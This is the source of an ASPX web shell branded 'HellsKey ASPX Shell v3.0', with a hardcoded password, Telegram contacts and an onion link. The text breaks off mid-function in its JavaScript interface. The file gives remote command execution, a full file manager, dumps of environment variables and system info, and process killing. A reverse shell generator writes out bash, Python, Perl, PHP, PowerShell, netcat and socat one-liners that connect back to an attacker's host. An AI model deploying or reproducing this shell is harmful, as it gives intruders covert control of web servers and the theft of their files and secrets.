<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.IO.Compression" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Net" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%@ Import Namespace="System.Runtime.InteropServices" %>

<script runat="server">
// ═══════════════════════════════════════════════════════════════════════════
//  HELLSKEY ASPX SHELL v3.0 — ADVANCED WEB SHELL
//  Team: HellsKey ViP Official
// ═══════════════════════════════════════════════════════════════════════════
const string PASSWORD = "HellsKey@2026";
const string TEAM     = "HellsKey ViP Official";
const string ADMIN    = "@HellSkeyBreach07";
const string CHANNEL  = "https://t.me/+Ef7j3CZRQkphNjUx";
const string DARKNET  = "http://afnyji4umhft33ccikqiyiumlpsajwzlvkopdkqgny5pj2rvtkxxptqd.onion";
const string VERSION  = "3.0";

// ─── Platform detection ───
bool IS_WIN { get { return Path.DirectorySeparatorChar == '\\'; } }
string SEP  { get { return IS_WIN ? "\\" : "/"; } }
string SH   { get { return IS_WIN ? "cmd.exe" : "/bin/sh"; } }
string SH_A { get { return IS_WIN ? "/c" : "-c"; } }
string ROOT { get { return IS_WIN ? "C:\\" : "/"; } }

// ═══════════════════════════════════════════════════════════════════════════
//  HELPERS
// ═══════════════════════════════════════════════════════════════════════════
string Exec(string cmd, int timeout = 30000) {
    try {
        var psi = new ProcessStartInfo(SH, SH_A + " " + cmd);
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError  = true;
        psi.UseShellExecute  = false;
        psi.CreateNoWindow   = true;
        psi.StandardOutputEncoding = Encoding.UTF8;
        psi.StandardErrorEncoding  = Encoding.UTF8;
        var p = Process.Start(psi);
        string out1 = p.StandardOutput.ReadToEnd();
        string out2 = p.StandardError.ReadToEnd();
        p.WaitForExit(timeout);
        return out1 + out2;
    } catch (Exception ex) { return "ERR: " + ex.Message; }
}

string JsonStr(string s) {
    if (s == null) return "";
    var sb = new StringBuilder();
    foreach (char c in s) {
        if (c == '"' || c == '\\') { sb.Append('\\'); sb.Append(c); }
        else if (c == '\n') sb.Append("\\n");
        else if (c == '\r') sb.Append("\\r");
        else if (c == '\t') sb.Append("\\t");
        else if (c < 32) sb.Append(" ");
        else sb.Append(c);
    }
    return sb.ToString();
}

string GetDir(string d) {
    if (string.IsNullOrEmpty(d)) return ROOT;
    try { return Path.GetFullPath(d); } catch { return ROOT; }
}

string Combine(string dir, string name) {
    return Path.Combine(dir, name);
}

// ═══════════════════════════════════════════════════════════════════════════
//  ROUTER
// ═══════════════════════════════════════════════════════════════════════════
void Page_Load(object sender, EventArgs e) {
    Response.Cache.SetCacheability(System.Web.HttpCacheability.NoCache);

    // Deployment test
    if (Request["test"] == "1") {
        Response.Write("HKASPX_" + (Request["r"] ?? "TEST"));
        Response.End(); return;
    }

    // Auth
    string p = Request["p"] ?? "";
    if (p != PASSWORD) {
        Response.Write("AUTH_REQUIRED");
        Response.End(); return;
    }

    // Action
    string a = Request["a"] ?? "";
    string c = Request["c"] ?? "";
    string d = Request["ls"] ?? Request["d"] ?? "";
    string f = Request["read"] ?? Request["f"] ?? "";

    if (a == "") {
        if (c != "")      a = "cmd";
        else if (d != "") a = "ls";
        else if (f != "") a = "read";
        else              a = "ui";
    }

    try {
        switch (a) {
            case "ui":       ShowUI(); break;
            case "cmd":      DoCmd(); break;
            case "ls":       DoLs(); break;
            case "read":     DoRead(); break;
            case "write":    DoWrite(); break;
            case "upload":   DoUpload(); break;
            case "download": DoDownload(); break;
            case "delete":   DoDelete(); break;
            case "rename":   DoRename(); break;
            case "mkdir":    DoMkdir(); break;
            case "chmod":    DoChmod(); break;
            case "zip":      DoZip(); break;
            case "unzip":    DoUnzip(); break;
            case "info":     DoInfo(); break;
            case "env":      DoEnv(); break;
            case "ps":       DoPs(); break;
            case "kill":     DoKill(); break;
            case "find":     DoFind(); break;
            case "ping":     DoPing(); break;
            case "port":     DoPort(); break;
            case "revshell": DoRevShell(); break;
            case "sqlite":   DoSQLite(); break;
            default: Response.Write("UNKNOWN_ACTION"); break;
        }
    } catch (Exception ex) {
        Response.Write("ERROR: " + ex.Message);
    }
    Response.End();
}

// ═══════════════════════════════════════════════════════════════════════════
//  CORE — Command Execution
// ═══════════════════════════════════════════════════════════════════════════
void DoCmd() {
    Response.ContentType = "text/plain; charset=utf-8";
    string cmd = Request["c"] ?? "";
    if (cmd == "") { Response.Write(""); return; }
    Response.Write(Exec(cmd, 30000));
}

// ═══════════════════════════════════════════════════════════════════════════
//  FILE MANAGER — List
// ═══════════════════════════════════════════════════════════════════════════
void DoLs() {
    Response.ContentType = "application/json; charset=utf-8";
    string d = GetDir(Request["d"] ?? "");
    var sb = new StringBuilder();
    sb.Append("[");
    bool first = true;

    try {
        // Parent dir
        if (d != ROOT) {
            string parent = Path.GetDirectoryName(d.TrimEnd(SEP[0])) ?? ROOT;
            sb.Append("{\"n\":\"..\",\"t\":\"d\",\"s\":0,\"m\":\"\"}");
            first = false;
        }

        foreach (string dir in Directory.GetDirectories(d)) {
            if (!first) sb.Append(","); first = false;
            string n = Path.GetFileName(dir);
            string m = "";
            try { m = Directory.GetLastWriteTime(dir).ToString("yyyy-MM-dd HH:mm"); } catch {}
            sb.Append("{\"n\":\"" + JsonStr(n) + "\",\"t\":\"d\",\"s\":0,\"m\":\"" + m + "\"}");
        }
        foreach (string file in Directory.GetFiles(d)) {
            if (!first) sb.Append(","); first = false;
            string n = Path.GetFileName(file);
            long s = 0; string m = "";
            try {
                var fi = new FileInfo(file);
                s = fi.Length;
                m = fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm");
            } catch {}
            sb.Append("{\"n\":\"" + JsonStr(n) + "\",\"t\":\"f\",\"s\":" + s + ",\"m\":\"" + m + "\"}");
        }
    } catch (Exception ex) {
        sb.Append("]");
        Response.Write("{\"error\":\"" + JsonStr(ex.Message) + "\"}");
        return;
    }
    sb.Append("]");
    Response.Write(sb.ToString());
}

// ═══════════════════════════════════════════════════════════════════════════
//  FILE MANAGER — Read / Write
// ═══════════════════════════════════════════════════════════════════════════
void DoRead() {
    string f = Request["f"] ?? "";
    if (f == "") { Response.Write(""); return; }
    Response.ContentType = "text/plain; charset=utf-8";
    try {
        string data = File.ReadAllText(f, Encoding.UTF8);
        Response.Write(data);
    } catch (Exception ex) {
        Response.Write("ERR: " + ex.Message);
    }
}

void DoWrite() {
    Response.ContentType = "text/plain; charset=utf-8";
    string f = Request["f"] ?? "";
    if (f == "") { Response.Write("NO_FILE"); return; }
    try {
        string body = new StreamReader(Request.InputStream, Encoding.UTF8).ReadToEnd();
        File.WriteAllText(f, body, Encoding.UTF8);
        Response.Write("OK");
    } catch (Exception ex) {
        Response.Write("ERR: " + ex.Message);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
//  FILE MANAGER — Upload / Download
// ═══════════════════════════════════════════════════════════════════════════
void DoUpload() {
    Response.ContentType = "text/plain; charset=utf-8";
    string d = GetDir(Request["d"] ?? "");
    if (Request.Files.Count == 0) { Response.Write("NO_FILE"); return; }
    try {
        int count = 0;
        var names = new List<string>();
        foreach (string key in Request.Files.AllKeys) {
            var fh = Request.Files[key];
            if (fh != null && fh.ContentLength > 0) {
                string name = Path.GetFileName(fh.FileName);
                string dest = Path.Combine(d, name);
                fh.SaveAs(dest);
                names.Add(name);
                count++;
            }
        }
        Response.Write("OK:" + count + ":" + string.Join(",", names.ToArray()));
    } catch (Exception ex) {
        Response.Write("ERR: " + ex.Message);
    }
}

void DoDownload() {
    string f = Request["f"] ?? "";
    if (f == "" || !File.Exists(f)) {
        Response.StatusCode = 404;
        Response.Write("NOT_FOUND");
        return;
    }
    try {
        var fi = new FileInfo(f);
        Response.ContentType = "application/octet-stream";
        Response.AddHeader("Content-Disposition", "attachment; filename=\"" + Path.GetFileName(f) + "\"");
        Response.AddHeader("Content-Length", fi.Length.ToString());
        Response.TransmitFile(f);
    } catch (Exception ex) {
        Response.Write("ERR: " + ex.Message);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
//  FILE MANAGER — Delete / Rename / Mkdir / Chmod
// ═══════════════════════════════════════════════════════════════════════════
void DoDelete() {
    Response.ContentType = "text/plain; charset=utf-8";
    string f = Request["f"] ?? "";
    if (f == "") { Response.Write("NO_FILE"); return; }
    try {
        if (Directory.Exists(f)) Directory.Delete(f, true);
        else if (File.Exists(f)) File.Delete(f);
        else { Response.Write("NOT_FOUND"); return; }
        Response.Write("OK");
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

void DoRename() {
    Response.ContentType = "text/plain; charset=utf-8";
    string f = Request["f"] ?? "";
    string n = Request["n"] ?? "";
    if (f == "" || n == "") { Response.Write("MISSING"); return; }
    try {
        string dir = Path.GetDirectoryName(f) ?? ROOT;
        string dest = Path.Combine(dir, n);
        if (Directory.Exists(f)) Directory.Move(f, dest);
        else if (File.Exists(f)) File.Move(f, dest);
        else { Response.Write("NOT_FOUND"); return; }
        Response.Write("OK");
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

void DoMkdir() {
    Response.ContentType = "text/plain; charset=utf-8";
    string d = Request["d"] ?? "";
    if (d == "") { Response.Write("NO_DIR"); return; }
    try {
        Directory.CreateDirectory(d);
        Response.Write("OK");
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

void DoChmod() {
    Response.ContentType = "text/plain; charset=utf-8";
    string f = Request["f"] ?? "";
    string m = Request["m"] ?? "755";
    if (f == "") { Response.Write("NO_FILE"); return; }
    try {
        Response.Write(Exec("chmod " + m + " \"" + f.Replace("\"", "\\\"") + "\" 2>&1", 5000));
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

// ═══════════════════════════════════════════════════════════════════════════
//  ARCHIVES — Zip / Unzip
// ═══════════════════════════════════════════════════════════════════════════
void DoZip() {
    Response.ContentType = "text/plain; charset=utf-8";
    string src = Request["f"] ?? "";
    string dst = Request["o"] ?? (src + ".zip");
    if (src == "") { Response.Write("NO_SOURCE"); return; }
    try {
        if (Directory.Exists(src)) {
            ZipDirectory(src, dst);
        } else if (File.Exists(src)) {
            using (var zs = new FileStream(dst, FileMode.Create))
            using (var za = new ZipArchive(zs, ZipArchiveMode.Create)) {
                za.CreateEntryFromFile(src, Path.GetFileName(src));
            }
        } else { Response.Write("NOT_FOUND"); return; }
        Response.Write("OK: " + dst + " (" + new FileInfo(dst).Length + " bytes)");
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

void ZipDirectory(string sourceDir, string zipPath) {
    using (var zs = new FileStream(zipPath, FileMode.Create))
    using (var za = new ZipArchive(zs, ZipArchiveMode.Create)) {
        AddDirToZip(za, sourceDir, "");
    }
}

void AddDirToZip(ZipArchive za, string sourceDir, string relPath) {
    string[] files = Directory.GetFiles(sourceDir);
    foreach (string f in files) {
        string entryName = relPath == "" ? Path.GetFileName(f) : relPath + "/" + Path.GetFileName(f);
        za.CreateEntryFromFile(f, entryName);
    }
    string[] dirs = Directory.GetDirectories(sourceDir);
    foreach (string d in dirs) {
        string dirName = Path.GetFileName(d);
        string newRel = relPath == "" ? dirName : relPath + "/" + dirName;
        AddDirToZip(za, d, newRel);
    }
}

void DoUnzip() {
    Response.ContentType = "text/plain; charset=utf-8";
    string f = Request["f"] ?? "";
    string d = Request["d"] ?? "";
    if (f == "") { Response.Write("NO_FILE"); return; }
    if (!File.Exists(f)) { Response.Write("NOT_FOUND"); return; }
    try {
        if (string.IsNullOrEmpty(d)) d = Path.GetDirectoryName(f) ?? ROOT;
        Directory.CreateDirectory(d);
        using (var zs = new FileStream(f, FileMode.Open, FileAccess.Read))
        using (var za = new ZipArchive(zs, ZipArchiveMode.Read)) {
            int count = 0;
            foreach (var entry in za.Entries) {
                string safe = entry.FullName.Replace("..", "").Replace("\\", "/");
                string dest = Path.Combine(d, safe.Replace("/", SEP));
                string destDir = Path.GetDirectoryName(dest);
                if (!string.IsNullOrEmpty(destDir)) Directory.CreateDirectory(destDir);
                if (!entry.FullName.EndsWith("/")) {
                    entry.ExtractToFile(dest, true);
                    count++;
                }
            }
            Response.Write("OK: extracted " + count + " files to " + d);
        }
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

// ═══════════════════════════════════════════════════════════════════════════
//  SYSTEM INFO
// ═══════════════════════════════════════════════════════════════════════════
void DoInfo() {
    Response.ContentType = "text/plain; charset=utf-8";
    var sb = new StringBuilder();
    sb.AppendLine("=== HELLSKEY ASPX SHELL v" + VERSION + " ===");
    sb.AppendLine("OS          : " + (IS_WIN ? "Windows" : "Linux/Unix"));
    sb.AppendLine("Platform    : " + Environment.OSVersion.Platform);
    sb.AppendLine("Version     : " + Environment.OSVersion);
    sb.AppendLine("MachineName : " + Environment.MachineName);
    sb.AppendLine("UserName    : " + Environment.UserName);
    sb.AppendLine("UserDomain  : " + Environment.UserDomainName);
    sb.AppendLine("CWD         : " + Environment.CurrentDirectory);
    sb.AppendLine("CLR Version : " + Environment.Version);
    sb.AppendLine("Processors  : " + Environment.ProcessorCount);
    sb.AppendLine("SystemDir   : " + Environment.SystemDirectory);
    sb.AppendLine("Memory      : " + GC.GetTotalMemory(false) + " bytes used");
    sb.AppendLine("PWD env     : " + Environment.GetEnvironmentVariable("PWD"));
    sb.AppendLine("PATH        : " + Environment.GetEnvironmentVariable("PATH"));
    sb.AppendLine("---");
    sb.AppendLine(Exec(IS_WIN ? "systeminfo | findstr /C:\"OS Name\" /C:\"OS Version\"" : "uname -a; id; hostname"));
    Response.Write(sb.ToString());
}

void DoEnv() {
    Response.ContentType = "text/plain; charset=utf-8";
    var sb = new StringBuilder();
    var env = Environment.GetEnvironmentVariables();
    foreach (string key in env.Keys) {
        sb.AppendLine(key + "=" + env[key]);
    }
    Response.Write(sb.ToString());
}

// ═══════════════════════════════════════════════════════════════════════════
//  PROCESS MANAGEMENT
// ═══════════════════════════════════════════════════════════════════════════
void DoPs() {
    Response.ContentType = "text/plain; charset=utf-8";
    Response.Write(Exec(IS_WIN ? "tasklist /FO TABLE" : "ps aux"));
}

void DoKill() {
    Response.ContentType = "text/plain; charset=utf-8";
    string pid = Request["pid"] ?? "";
    if (pid == "") { Response.Write("NO_PID"); return; }
    Response.Write(Exec(IS_WIN ? "taskkill /F /PID " + pid : "kill -9 " + pid));
}

// ═══════════════════════════════════════════════════════════════════════════
//  SEARCH
// ═══════════════════════════════════════════════════════════════════════════
void DoFind() {
    Response.ContentType = "text/plain; charset=utf-8";
    string d = Request["d"] ?? ROOT;
    string q = Request["q"] ?? "";
    if (q == "") { Response.Write("NO_QUERY"); return; }
    string cmd = IS_WIN
        ? "dir /S /B \"" + d + "\\*" + q + "*\" 2>nul"
        : "find " + d.Replace(" ", "\\ ") + " -name '*" + q + "*' 2>/dev/null | head -100";
    Response.Write(Exec(cmd, 20000));
}

// ═══════════════════════════════════════════════════════════════════════════
//  NETWORK TOOLS
// ═══════════════════════════════════════════════════════════════════════════
void DoPing() {
    Response.ContentType = "text/plain; charset=utf-8";
    string h = Request["h"] ?? "";
    if (h == "") { Response.Write("NO_HOST"); return; }
    Response.Write(Exec(IS_WIN ? "ping -n 3 " + h : "ping -c 3 " + h, 15000));
}

void DoPort() {
    Response.ContentType = "text/plain; charset=utf-8";
    string h = Request["h"] ?? "";
    string p = Request["p"] ?? "";
    if (h == "" || p == "") { Response.Write("MISSING"); return; }
    try {
        using (var tcp = new TcpClient()) {
            var r = tcp.BeginConnect(h, int.Parse(p), null, null);
            bool ok = r.AsyncWaitHandle.WaitOne(5000);
            if (ok && tcp.Connected) {
                Response.Write("OPEN " + h + ":" + p);
                tcp.EndConnect(r);
            } else {
                Response.Write("CLOSED " + h + ":" + p);
            }
        }
    } catch (Exception ex) { Response.Write("CLOSED " + h + ":" + p); }
}

// ═══════════════════════════════════════════════════════════════════════════
//  REVERSE SHELL GENERATOR
// ═══════════════════════════════════════════════════════════════════════════
void DoRevShell() {
    Response.ContentType = "text/plain; charset=utf-8";
    string host = Request["h"] ?? "";
    string port = Request["p"] ?? "";
    if (host == "" || port == "") { Response.Write("MISSING"); return; }

    var sb = new StringBuilder();
    sb.AppendLine("=== REVERSE SHELL PAYLOADS for " + host + ":" + port + " ===");
    sb.AppendLine();
    sb.AppendLine("── BASH ──");
    sb.AppendLine("bash -i >& /dev/tcp/" + host + "/" + port + " 0>&1");
    sb.AppendLine();
    sb.AppendLine("── PYTHON3 ──");
    sb.AppendLine("python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"" + host + "\"," + port + "));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'");
    sb.AppendLine();
    sb.AppendLine("── PERL ──");
    sb.AppendLine("perl -e 'use Socket;$i=\"" + host + "\";$p=" + port + ";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'");
    sb.AppendLine();
    sb.AppendLine("── PHP ──");
    sb.AppendLine("php -r '$s=fsockopen(\"" + host + "\"," + port + ");exec(\"/bin/sh -i <&3 >&3 2>&3\");'");
    sb.AppendLine();
    sb.AppendLine("── POWERSHELL ──");
    sb.AppendLine("powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('" + host + "'," + port + ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String);$sb2=$sb+'PS '+ (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()\"");
    sb.AppendLine();
    sb.AppendLine("── CMD.EXE ──");
    sb.AppendLine("cmd.exe /c powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('" + host + "'," + port + ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String);$sb2=$sb+'PS '+ (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()\"");
    sb.AppendLine();
    sb.AppendLine("── NETCAT (if available) ──");
    sb.AppendLine("nc " + host + " " + port + " -e /bin/sh");
    sb.AppendLine("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc " + host + " " + port + " >/tmp/f");
    sb.AppendLine();
    sb.AppendLine("── SOCAT ──");
    sb.AppendLine("socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:" + host + ":" + port);
    Response.Write(sb.ToString());
}

// ═══════════════════════════════════════════════════════════════════════════
//  SQLITE QUERY
// ═══════════════════════════════════════════════════════════════════════════
void DoSQLite() {
    Response.ContentType = "text/plain; charset=utf-8";
    string f = Request["f"] ?? "";
    string q = Request["q"] ?? "";
    if (f == "" || q == "") { Response.Write("MISSING"); return; }
    string sqlite = IS_WIN ? "sqlite3.exe" : "sqlite3";
    Response.Write(Exec(sqlite + " \"" + f.Replace("\"", "\\\"") + "\" \"" + q.Replace("\"", "\\\"") + "\" 2>&1", 10000));
}

// ═══════════════════════════════════════════════════════════════════════════
//  UI — Complete Web Interface
// ═══════════════════════════════════════════════════════════════════════════
void ShowUI() {
    Response.ContentType = "text/html; charset=utf-8";
    string os = IS_WIN ? "Windows" : "Linux";
    string host = Environment.MachineName;
    string user = Environment.UserName;
    string p = PASSWORD;
    string html = @"<!DOCTYPE html>
<html><head><meta charset='utf-8'>
<title>HellsKey ASPX Shell v" + VERSION + @"</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:'Segoe UI',Consolas,monospace}
body{background:#000;color:#d0d8e0;min-height:100vh;padding:20px;font-size:13px}
.hdr{background:linear-gradient(135deg,#001a33,#000a14);border:1px solid #0078d4;border-radius:12px;padding:18px 24px;margin-bottom:18px}
.hdr h1{color:#2899f5;font-size:22px;letter-spacing:2px}
.hdr .sub{color:#888;font-size:11px;margin-top:4px}
.hdr .team{color:#ff6ec7;font-size:12px;font-weight:700;margin-top:8px}
.hdr .team a{color:#00d9ff;text-decoration:none}
.tabs{display:flex;gap:6px;margin-bottom:16px;border-bottom:2px solid #333}
.tab{padding:10px 20px;background:#0e0e14;color:#888;border:none;border-radius:8px 8px 0 0;cursor:pointer;font-weight:700;font-size:12px;letter-spacing:1px}
.tab.active{background:#0078d4;color:#fff}
.tab:hover:not(.active){background:#1c1c25;color:#ccc}
.panel{background:#0e0e14;border:1px solid #333;border-radius:12px;padding:20px;display:none}
.panel.active{display:block}
.row{display:flex;gap:10px;margin-bottom:12px;align-items:center}
input[type=text],textarea{flex:1;background:#000;border:1px solid #444;color:#00d9ff;padding:10px;border-radius:6px;font-family:Consolas,monospace;font-size:13px}
textarea{min-height:120px;resize:vertical;width:100%}
button{background:#0078d4;color:#fff;border:none;padding:10px 18px;border-radius:6px;cursor:pointer;font-weight:700;font-size:12px;letter-spacing:1px}
button:hover{background:#2899f5}
button.red{background:#c9302c}button.red:hover{background:#e74c3c}
button.green{background:#008855}button.green:hover{background:#00aa6b}
button.sm{padding:6px 12px;font-size:11px}
.out{background:#000;border:1px solid #222;border-radius:8px;padding:14px;font-family:Consolas,monospace;font-size:12px;color:#00ff88;white-space:pre-wrap;max-height:500px;overflow-y:auto;margin-top:12px}
table{width:100%;border-collapse:collapse;font-family:Consolas,monospace;font-size:12px}
th{background:#1c1c25;color:#2899f5;padding:10px;text-align:left;border-bottom:2px solid #0078d4}
td{padding:8px;border-bottom:1px solid #1a1a1a}
tr:hover{background:#14141b}
.d{color:#ffcc00}.f{color:#66e8ff}.sz{color:#888}
.actions button{opacity:0.8;margin-right:4px;padding:4px 8px;font-size:10px}
.st{color:#00ff88;padding:8px;border-radius:4px;margin-bottom:12px}
.st.err{background:rgba(255,51,102,0.15);color:#ff3366;border:1px solid #ff3366}
.st.ok{background:rgba(0,255,136,0.15);color:#00ff88;border:1px solid #00ff88}
.footer{margin-top:20px;text-align:center;color:#555;font-size:11px}
.footer .team{color:#ff6ec7}
</style></head>
<body>
<div class='hdr'>
<h1>⚡ HELLSKEY ASPX SHELL v" + VERSION + @"</h1>
<div class='sub'>OS: " + os + @" | Host: " + host + @" | User: " + user + @"</div>
<div class='team'>Team: " + TEAM + @" · Admin: <a href='https://t.me/" + ADMIN.TrimStart('@') + @"'>" + ADMIN + @"</a> · Channel: <a href='" + CHANNEL + @"'>Telegram</a></div>
</div>

<div class='tabs'>
<button class='tab active' onclick='openTab(0)'>📁 FILES</button>
<button class='tab' onclick='openTab(1)'>⌨ TERMINAL</button>
<button class='tab' onclick='openTab(2)'>🔧 SYSTEM</button>
<button class='tab' onclick='openTab(3)'>🌐 NETWORK</button>
<button class='tab' onclick='openTab(4)'>💀 REVSHELL</button>
</div>

<div class='panel active' id='panel0'>
<div class='row'>
<input type='text' id='cwd' value='/'>
<button onclick='ls()'>Go</button>
<button onclick='newDir()'>New Dir</button>
<input type='file' id='upfile' multiple style='flex:1;padding:6px'>
<button class='green' onclick='upload()'>Upload</button>
</div>
<div id='filelist'></div>
</div>

<div class='panel' id='panel1'>
<div class='row'>
<input type='text' id='cmd' placeholder='Enter shell command...'>
<button onclick='runCmd()'>Run</button>
</div>
<div class='out' id='cmdout'>Ready. Type a command.</div>
</div>

<div class='panel' id='panel2'>
<div class='row'>
<button onclick='sysinfo()'>System Info</button>
<button onclick='envs()'>Environment</button>
<button onclick='procs()'>Processes</button>
</div>
<div class='out' id='sysout'>Click a button.</div>
</div>

<div class='panel' id='panel3'>
<div class='row'>
<input type='text' id='net_host' placeholder='Host or IP'>
<input type='text' id='net_port' placeholder='Port (for scan)' style='max-width:120px'>
<button onclick='ping()'>Ping</button>
<button onclick='portscan()'>Port Check</button>
</div>
<div class='out' id='netout'>Click a button.</div>
</div>

<div class='panel' id='panel4'>
<div class='row'>
<input type='text' id='rs_host' placeholder='Your IP'>
<input type='text' id='rs_port' placeholder='Port' style='max-width:120px'>
<button onclick='revshell()'>Generate Payloads</button>
</div>
<div class='out' id='rsout'>Enter your IP and port.</div>
</div>

<div class='footer'>
<span class='team'>" + TEAM + @"</span> · Admin: " + ADMIN + @" · v" + VERSION + @"
</div>

<script>
var P = '" + p + @"';
var PWC = ''; // password (unused, in URL)

function api(params, cb, method) {
    var q = '?p=' + encodeURIComponent(P);
    for (var k in params) q += '&' + k + '=' + encodeURIComponent(params[k]);
    var x = new XMLHttpRequest();
    x.open(method || 'GET', q, true);
    x.onload = function() { cb(x.responseText); };
    x.send();
}

function openTab(i) {
    document.querySelectorAll('.tab').forEach(function(t, j) { t.classList.toggle('active', i === j); });
    document.querySelectorAll('.panel').forEach(function(p, j) { p.classList.toggle('active', i === j); });
}

function ls() {
    var d = document.getElementById('cwd').value;
    api({a: 'ls', d: d}, function(txt) {
        try {
            var arr = JSON.parse(txt);
            if (arr.error) { document.getElementById('filelist').innerHTML = '<div class=\"st err\">' + arr.error + '</div>'; return; }
            var html = '<table><tr><th>Name</th><th>Type</th><th>Size</th><th>Modified</th><th>Actions</th></tr>';
            arr.forEach(function(x) {
                var full = (d.endsWith('/') ? d : d + '/') + x.n;
                var cls = x.t === 'd' ? 'd' : 'f';
                var type = x.t === 'd' ? '📁' : '📄';
                var act = '';
                if (x.n === '..') {
                    act = '<button class=\"sm\" onclick=\"goUp()\">UP</button>';
                } else if (x.t === 'd') {
                    act = '<button class=\"sm\" onclick=\"cdTo(this)\" data-path=\"' + full + '\">Enter</button>' +
                          '<button class=\"sm red\" onclick=\"del(this)\" data-path=\"' + full + '\">Del</button>';
                } else {
                    act = '<button class=\"sm\" onclick=\"readFile(this)\" data-path=\"' + full + '\">View</button>' +
                          '<button class=\"sm\" onclick=\"dl(this)\" data-path=\"' + full + '\">Get</button>' +
                          '<button class=\"sm\" onclick=\"ren(this)\" data-path=\"' + full + '\">Ren</button>' +
                          '<button class=\"sm red\" onclick=\"del(this)\" data-path=\"' + full + '\">Del</button>';
                }
                html += '<tr><td class=\"' + cls + '\">' + type + ' ' + x.n + '</td><td>' + (x.t === 'd' ? 'DIR' : 'FILE') + '</td><td class=\"sz\">' + (x.s || '') + '</td><td class=\"sz\">' + (x.m || '') + '</td><td class=\"actions\">' + act + '</td></tr>';
            });
            html += '</table>';
            document.getElementById('filelist').innerHTML = html;
        } catch (e) { document.getElementById('filelist').innerHTML = '<div class=\"st err\">Parse error: ' + e + '</div>'; }
    });
}

function goUp() {
    var d = document.getElementById('cwd').value;
    var parts = d.split('/').filter(Boolean);
    parts.pop();
    var up = '/' + parts.join('/');
    document.getElementById('cwd').value = up || '/';
    ls();
}

function cdTo(el) {
    document.getElementById('cwd').value = el.getAttribute('data-path');
    ls();
}

function readFile(el) {
    var f = el.getAttribute('data-path');
    api({a: 'read', f: f}, function(txt) {
        openTab(1);
        document.getElementById('cmd').value = '// ' + f;
        document.getElementById('cmdout').textContent = txt;
    });
}

function dl(el) {
    var f = el.getAttribute('data-path');
    window.location = '?p=' + encodeURIComponent(P) + '&a=download&f=' + encodeURIComponent(f);
}

function del(el) {
    var f = el.getAttribute('data-path');
    if (!confirm('Delete ' + f + '?')) return;
    api({a: 'delete', f: f}, function(txt) {
        if (txt === 'OK') { ls(); } else { alert('Error: ' + txt); }
    });
}

function ren(el) {
    var f = el.getAttribute('data-path');
    var n = prompt('New name:', f.split('/').pop());
    if (!n) return;
    api({a: 'rename', f: f, n: n}, function(txt) {
        if (txt === 'OK') { ls(); } else { alert('Error: ' + txt); }
    });
}

function newDir() {
    var d = document.getElementById('cwd').value;
    var n = prompt('New directory name:');
    if (!n) return;
    var full = (d.endsWith('/') ? d : d + '/') + n;
    api({a: 'mkdir', d: full}, function(txt) {
        if (txt === 'OK') { ls(); } else { alert('Error: ' + txt); }
    });
}

function upload() {
    var files = document.getElementById('upfile').files;
    if (!files.length) { alert('Select file first'); return; }
    var d = document.getElementById('cwd').value;
    var fd = new FormData();
    for (var i = 0; i < files.length; i++) fd.append('f' + i, files[i]);
    var x = new XMLHttpRequest();
    x.open('POST', '?p=' + encodeURIComponent(P) + '&a=upload&d=' + encodeURIComponent(d), true);
    x.onload = function() {
        if (x.responseText.startsWith('OK')) { ls(); } else { alert('Upload: ' + x.responseText); }
    };
    x.send(fd);
}

function runCmd() {
    var c = document.getElementById('cmd').value;
    if (!c) return;
    document.getElementById('cmdout').textContent = 'Running...';
    api({a: 'cmd', c: c}, function(txt) {
        document.getElementById('cmdout').textContent = txt || '(no output)';
    });
}

function sysinfo() {
    document.getElementById('sysout').textContent = 'Loading...';
    api({a: 'info'}, function(t) { document.getElementById('sysout').textContent = t; });
}

function envs() {
    document.getElementById('sysout').textContent = 'Loading...';
    api({a: 'env'}, function(t) { document.getElementById('sysout').textContent = t; });
}

function procs() {
    document.getElementById('sysout').textContent = 'Loading...';
    api({a: 'ps'}, function(t) { document.getElementById('sysout').textContent = t; });
}

function ping() {
    var h = document.getElementById('net_host').value;
    if (!h) return;
    document.getElementById('netout').textContent = 'Pinging...';
    api({a: 'ping', h: h}, function(t) { document.getElementById('netout').textContent = t; });
}

function portscan() {
    var h = document.getElementById('net_host').value;
    var p = document.getElementById('net_port').value;
